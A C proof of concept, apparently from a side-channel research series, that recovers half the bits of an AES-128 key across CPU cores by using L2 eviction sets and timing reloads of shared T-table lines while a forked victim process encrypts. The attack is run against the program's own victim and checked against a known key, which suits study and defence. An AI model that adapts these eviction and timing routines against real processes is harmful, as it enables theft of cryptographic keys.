/* xcore_aes.c — Stage 2 HEADLINE: cross-core AES-128 round-1 key recovery.
 *
 * THE REAL THREAT MODEL.
 *   VICTIM  (core 1): holds a secret AES-128 key, encrypts attacker-chosen
 *                     plaintexts with table-based AES (the SHARED Te tables).
 *                     It NEVER reveals the key.
 *   ATTACKER(core 0): never reads the victim's memory. It uses the surgical
 *                     L2 eviction set (validated in l2_evset.c) to knock ONE
 *                     watched Te line out of the shared, INCLUSIVE L2, asks the
 *                     victim to encrypt, then times that line. An L2 hit means
 *                     the victim pulled it back -> that table line was accessed
 *                     during this encryption. This is cross-core Evict+Reload.
 *
 * WHY THE KEY FALLS OUT (round-1 relation).
 *   Round 1 indexes Te[ plaintext XOR key ], and each 1 KB table is 16 cache
 *   lines of 16 entries, so  line = index >> 4  and, since XOR has no carry,
 *       top_nibble(index) = top_nibble(plaintext) XOR top_nibble(key).
 *   Watch a FIXED line L and sweep plaintext byte j's top nibble n: line L is
 *   "always hot" exactly when  n XOR top_nibble(key[j]) == L, i.e.
 *       top_nibble(key[j]) = L XOR n.
 *   The always-hot n for each byte recovers the top nibble of all 16 key bytes
 *   = 16 x 4 = 64 of the 128 key bits -- across a real process AND core boundary.
 *   (Byte j is indexed through table Te(j mod 4) in round 1; see tables[j&3].)
 *
 * CROSS-CORE ANALOGUE of the Stage-1 phase2_2proc.c. Two changes, both pieces
 * we already validated in Stage 2:
 *   1. the Te tables live in a SHARED HUGE PAGE -> the attacker knows their L2
 *      sets (a 2 MB huge page makes virtual[20:0] == physical[20:0], so the L2
 *      set index bits [15:6] are known from the virtual address);
 *   2. eviction is the surgical L2 eviction set -> 64 congruent lines (64 KB
 *      stride, spread over 2 huge pages to cover the 4-bank interleave), NOT a
 *      2.5 MB thrash.
 *   The INCLUSIVE L2 -- core 1's access evicting/filling a line visible from
 *   core 0 -- is the whole reason the leak crosses the core boundary.
 *
 * NEEDS 3 HUGE PAGES (1 shared tables + 2 eviction pool). They do NOT persist
 * (nr_hugepages reclaims to 0); re-reserve immediately before running:
 *   sudo sh -c 'sync; echo 3 > /proc/sys/vm/drop_caches; echo 1 > /proc/sys/vm/compact_memory; echo 16 > /proc/sys/vm/nr_hugepages'
 *
 * BUILD & RUN (pins itself; no taskset needed):
 *   gcc -O2 xcore_aes.c -o xcore_aes && ./xcore_aes
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sched.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/wait.h>
#ifndef MAP_HUGETLB
#define MAP_HUGETLB 0x40000
#endif

/* ---------------- table-based AES-128 (identical engine to phase2_2proc) --- */
static const uint8_t sbox[256]={
0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16};
static const uint8_t Rcon[11]={0,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36};

uint32_t *Te0,*Te1,*Te2,*Te3;   /* live in the SHARED HUGE PAGE */
static uint32_t RK[44];
#define ROTR32(x,n) (((x)>>(n))|((x)<<(32-(n))))
#define GETU32(p) (((uint32_t)(p)[0]<<24)^((uint32_t)(p)[1]<<16)^((uint32_t)(p)[2]<<8)^((uint32_t)(p)[3]))
#define PUTU32(p,v) do{(p)[0]=(uint8_t)((v)>>24);(p)[1]=(uint8_t)((v)>>16);(p)[2]=(uint8_t)((v)>>8);(p)[3]=(uint8_t)(v);}while(0)
static inline uint8_t xtime(uint8_t x){ return (uint8_t)((x<<1)^((x>>7)*0x1b)); }
static void aes_init(void){
    for(int x=0;x<256;x++){ uint8_t s=sbox[x],s2=xtime(s),s3=s2^s;
        uint32_t t=((uint32_t)s2<<24)|((uint32_t)s<<16)|((uint32_t)s<<8)|s3;
        Te0[x]=t; Te1[x]=ROTR32(t,8); Te2[x]=ROTR32(t,16); Te3[x]=ROTR32(t,24);} }
static void aes_set_key(const uint8_t key[16]){
    for(int i=0;i<4;i++) RK[i]=GETU32(key+4*i);
    for(int i=4;i<44;i++){ uint32_t t=RK[i-1];
        if(i%4==0){ t=ROTR32(t,24);
            t=((uint32_t)sbox[(t>>24)&0xff]<<24)^((uint32_t)sbox[(t>>16)&0xff]<<16)^((uint32_t)sbox[(t>>8)&0xff]<<8)^((uint32_t)sbox[t&0xff]);
            t^=(uint32_t)Rcon[i/4]<<24; }
        RK[i]=RK[i-4]^t; } }
static void aes_encrypt(const uint8_t in[16], uint8_t out[16]){
    uint32_t s0,s1,s2,s3,t0,t1,t2,t3;
    s0=GETU32(in)^RK[0]; s1=GETU32(in+4)^RK[1]; s2=GETU32(in+8)^RK[2]; s3=GETU32(in+12)^RK[3];
    for(int r=1;r<10;r++){
        t0=Te0[s0>>24]^Te1[(s1>>16)&0xff]^Te2[(s2>>8)&0xff]^Te3[s3&0xff]^RK[4*r+0];
        t1=Te0[s1>>24]^Te1[(s2>>16)&0xff]^Te2[(s3>>8)&0xff]^Te3[s0&0xff]^RK[4*r+1];
        t2=Te0[s2>>24]^Te1[(s3>>16)&0xff]^Te2[(s0>>8)&0xff]^Te3[s1&0xff]^RK[4*r+2];
        t3=Te0[s3>>24]^Te1[(s0>>16)&0xff]^Te2[(s1>>8)&0xff]^Te3[s2&0xff]^RK[4*r+3];
        s0=t0;s1=t1;s2=t2;s3=t3; }
    t0=((uint32_t)sbox[s0>>24]<<24)^((uint32_t)sbox[(s1>>16)&0xff]<<16)^((uint32_t)sbox[(s2>>8)&0xff]<<8)^sbox[s3&0xff]^RK[40];
    t1=((uint32_t)sbox[s1>>24]<<24)^((uint32_t)sbox[(s2>>16)&0xff]<<16)^((uint32_t)sbox[(s3>>8)&0xff]<<8)^sbox[s0&0xff]^RK[41];
    t2=((uint32_t)sbox[s2>>24]<<24)^((uint32_t)sbox[(s3>>16)&0xff]<<16)^((uint32_t)sbox[(s0>>8)&0xff]<<8)^sbox[s1&0xff]^RK[42];
    t3=((uint32_t)sbox[s3>>24]<<24)^((uint32_t)sbox[(s0>>16)&0xff]<<16)^((uint32_t)sbox[(s1>>8)&0xff]<<8)^sbox[s2&0xff]^RK[43];
    PUTU32(out,t0);PUTU32(out+4,t1);PUTU32(out+8,t2);PUTU32(out+12,t3); }

/* ---------------- timing + pinning --------------------------------------- */
static volatile uint8_t g_sink;
static inline uint64_t time_access(const volatile uint8_t *p){
    uint64_t a,b; uint8_t v;
    __asm__ volatile("rdcycle %0":"=r"(a)::"memory");
    v=*p;
    __asm__ volatile("rdcycle %0":"=r"(b):"r"(v):"memory");
    g_sink=v; return b-a; }
static void pin(int core){ cpu_set_t s; CPU_ZERO(&s); CPU_SET(core,&s); if(sched_setaffinity(0,sizeof s,&s)) perror("pin"); }
static int cmp_u64(const void*a,const void*b){uint64_t x=*(const uint64_t*)a,y=*(const uint64_t*)b;return (x>y)-(x<y);}

/* ---------------- shared layout + geometry ------------------------------- */
typedef struct { volatile uint64_t req,ack; volatile int finished; volatile uint8_t pt[16]; volatile uint8_t truth[16]; } ctrl_t;

#define CORE_VICTIM   1
#define CORE_ATTACKER 0
#define HPAGE     (2*1024*1024)
#define TABLES_OFF 4096          /* Te tables start one 4 KB slot into the shared huge page */
#define MON_LINE  8              /* watch a MIDDLE table line (dodges set-0 context-switch pollution) */
#define SAMPLES   4000           /* per candidate nibble; cross-core is noisier, so more than Stage 1 */
#define CAL       2000           /* calibration trials per level */

/* L2 eviction set (the attack primitive): 64 congruent lines, 64 KB stride,
 * spread across 2 huge pages for the 4-bank interleave (Stage-2 finding). */
#define EV_PAGES   2
#define EV_PER_HP  32
#define EV_N       (EV_PAGES*EV_PER_HP)
/* L1 eviction set (calibration only): used to read the L2-resident latency by
 * pushing the watched line out of core 0's private L1 while it stays in L2. */
#define EV_L1      24

static uint8_t *shared;              /* shared huge page: ctrl + Te tables */
static uint8_t *pool;                /* EV_PAGES private huge pages: L2 evict pool */
static uint8_t *l1buf;               /* regular pages: L1 evict pool (calibration) */
static volatile uint8_t *l2set[EV_N];
static volatile uint8_t *l1set[EV_L1];

/* L2-congruent candidates: same offset-within-huge-page (so bits [15:6] match
 * the watched line), stepping 64 KB keeps [15:0] fixed across both pool pages. */
static void make_l2_evset(const volatile void *mon){
    size_t o=(uintptr_t)mon-(uintptr_t)shared;     /* offset within the shared huge page */
    int idx=0;
    for(int hp=0;hp<EV_PAGES;hp++)
        for(int k=0;k<EV_PER_HP;k++)
            l2set[idx++]=pool+(size_t)hp*HPAGE + o + (size_t)k*0x10000;
}
static inline void evict_l2(void){ uint8_t s=0; for(int pass=0;pass<2;pass++) for(int k=0;k<EV_N;k++) s+=*l2set[k]; g_sink=s; }
/* L1-congruent candidates: same bits [11:6], 4 KB stride (these land in 24
 * different L2 sets, so they evict L1 but leave the watched line in L2). */
static void make_l1_evset(const volatile void *mon){
    uintptr_t o=(uintptr_t)mon&0xFC0; for(int k=0;k<EV_L1;k++) l1set[k]=l1buf+o+(size_t)k*4096;
}
static inline void evict_l1(void){ uint8_t s=0; for(int r=0;r<2;r++) for(int k=0;k<EV_L1;k++) s+=*l1set[k]; g_sink=s; }

int main(void){
    /* shared huge page: ctrl at offset 0, Te tables at TABLES_OFF */
    shared=mmap(NULL,HPAGE,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS|MAP_HUGETLB,-1,0);
    if(shared==MAP_FAILED){ perror("mmap shared HUGETLB (reserve huge pages first)"); return 1; }
    memset(shared,0,HPAGE);
    ctrl_t *ctrl=(ctrl_t*)shared;
    Te0=(uint32_t*)(shared+TABLES_OFF); Te1=Te0+256; Te2=Te1+256; Te3=Te2+256;
    aes_init();
    /* a TLB-warm sibling far from any table line and NOT L2-congruent with it */
    volatile uint8_t *tlbwarm=shared+HPAGE-64;

    pid_t pid=fork();
    if(pid<0){ perror("fork"); return 1; }
    if(pid==0){
        /* ---------------- VICTIM (core 1) ---------------- */
        pin(CORE_VICTIM);
        srand((unsigned)time(NULL) ^ (getpid()<<16) ^ 0x5bd1e995u);
        uint8_t kv[16]; for(int i=0;i<16;i++) kv[i]=rand()&0xFF;
        aes_set_key(kv);
        for(int i=0;i<16;i++) ctrl->truth[i]=kv[i];   /* ground truth, for scoring only */
        __sync_synchronize();
        uint64_t a=0;
        for(;;){
            while(ctrl->req==a){ if(ctrl->finished) _exit(0); sched_yield(); }
            if(ctrl->finished) _exit(0);
            a=ctrl->req; __sync_synchronize();
            uint8_t in[16],out[16];
            for(int i=0;i<16;i++) in[i]=ctrl->pt[i];
            aes_encrypt(in,out);
            g_sink ^= out[0]^out[7]^out[15];          /* consume ciphertext: keep accesses alive at -O2 */
            __sync_synchronize();
            ctrl->ack=a;
        }
    }

    /* ---------------- ATTACKER (core 0) ---------------- */
    pin(CORE_ATTACKER);
    srand((unsigned)time(NULL)+777);
    pool=mmap(NULL,(size_t)EV_PAGES*HPAGE,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS|MAP_HUGETLB,-1,0);
    if(pool==MAP_FAILED){ perror("mmap pool HUGETLB"); ctrl->finished=1; return 1; }
    memset(pool,1,(size_t)EV_PAGES*HPAGE);
    if(posix_memalign((void**)&l1buf,4096,(size_t)(EV_L1+2)*4096)){ ctrl->finished=1; return 1; }
    memset(l1buf,1,(size_t)(EV_L1+2)*4096);

    uint32_t *tables[4]={Te0,Te1,Te2,Te3};

    /* ---- calibrate the L2 (hit) vs DRAM (evicted) threshold ---- */
    const volatile uint8_t *m0=(const volatile uint8_t*)Te0 + MON_LINE*64;
    make_l1_evset(m0); make_l2_evset(m0);
    static uint64_t cs[CAL];
    for(int i=0;i<CAL;i++){ (void)*m0; evict_l1(); cs[i]=time_access(m0); }       /* line stays in L2 */
    qsort(cs,CAL,sizeof cs[0],cmp_u64); uint64_t t_l2=cs[CAL/2];
    for(int i=0;i<CAL;i++){ evict_l2(); cs[i]=time_access(m0); }                  /* pushed to DRAM */
    qsort(cs,CAL,sizeof cs[0],cmp_u64); uint64_t t_dram=cs[CAL/2];
    uint64_t thresh=(t_l2+t_dram)/2; if(thresh<=t_l2+4) thresh=t_l2+5;
    printf("calibration: L2-hit=%llu  DRAM=%llu  -> threshold=%llu cycles\n",
        (unsigned long long)t_l2,(unsigned long long)t_dram,(unsigned long long)thresh);
    printf("attacking: VICTIM core %d (secret key), ATTACKER core %d, shared L2 Evict+Reload...\n\n",
        CORE_VICTIM,CORE_ATTACKER);
    printf("byte | table | recovered | actual | hot-rate | margin | ok\n");
    printf("-----+-------+-----------+--------+----------+--------+----\n"); fflush(stdout);

    struct timespec w0,w1; clock_gettime(CLOCK_MONOTONIC,&w0);
    int correct=0; uint8_t rec[16];
    uint64_t rc=0;
    for(int j=0;j<16;j++){
        const volatile uint8_t *mon=(const volatile uint8_t*)tables[j&3] + MON_LINE*64;
        make_l2_evset(mon);
        double rate[16]; int best=0;
        for(int n=0;n<16;n++){
            int hits=0;
            for(int s=0;s<SAMPLES;s++){
                for(int i=0;i<16;i++) ctrl->pt[i]=rand()&0xFF;
                ctrl->pt[j]=(uint8_t)((n<<4)|(rand()&0x0F));   /* fix top nibble = n */
                evict_l2();                                    /* knock watched line out of shared L2 */
                __sync_synchronize();
                uint64_t r=++rc; ctrl->req=r;                  /* ask victim (core 1) to encrypt */
                while(ctrl->ack!=r) sched_yield();
                __sync_synchronize();
                (void)*tlbwarm;                                /* keep shared-page TLB entry warm */
                if(time_access(mon)<thresh) hits++;            /* reload: fast => victim used this line */
            }
            rate[n]=(double)hits/SAMPLES;
            if(rate[n]>rate[best]) best=n;
        }
        /* runner-up, to report the signal margin (confidence of the spike) */
        int second=-1;
        for(int n=0;n<16;n++) if(n!=best && (second<0 || rate[n]>rate[second])) second=n;
        rec[j]=(uint8_t)(MON_LINE ^ best);
        int act=ctrl->truth[j]>>4, ok=(rec[j]==act);
        correct+=ok;
        printf("  %2d |  Te%d  |    0x%X    |  0x%X   |  %5.1f%%  | %+5.1f%% | %s\n",
            j, j&3, rec[j], act, 100.0*rate[best], 100.0*(rate[best]-rate[second]), ok?"OK":"X");
        fflush(stdout);
    }
    clock_gettime(CLOCK_MONOTONIC,&w1);
    double secs=(w1.tv_sec-w0.tv_sec)+(w1.tv_nsec-w0.tv_nsec)/1e9;
    ctrl->finished=1; __sync_synchronize();
    waitpid(pid,NULL,0);

    printf("\nrecovered top nibbles: "); for(int j=0;j<16;j++) printf("%X",rec[j]);
    printf("\nactual    top nibbles: "); for(int j=0;j<16;j++) printf("%X",ctrl->truth[j]>>4);
    printf("\n\n%d / 16 key-byte nibbles recovered ACROSS CORES  (%d of 128 key bits)\n", correct, correct*4);
    printf("time: %.1f s\n", secs);
    return correct!=16;
}
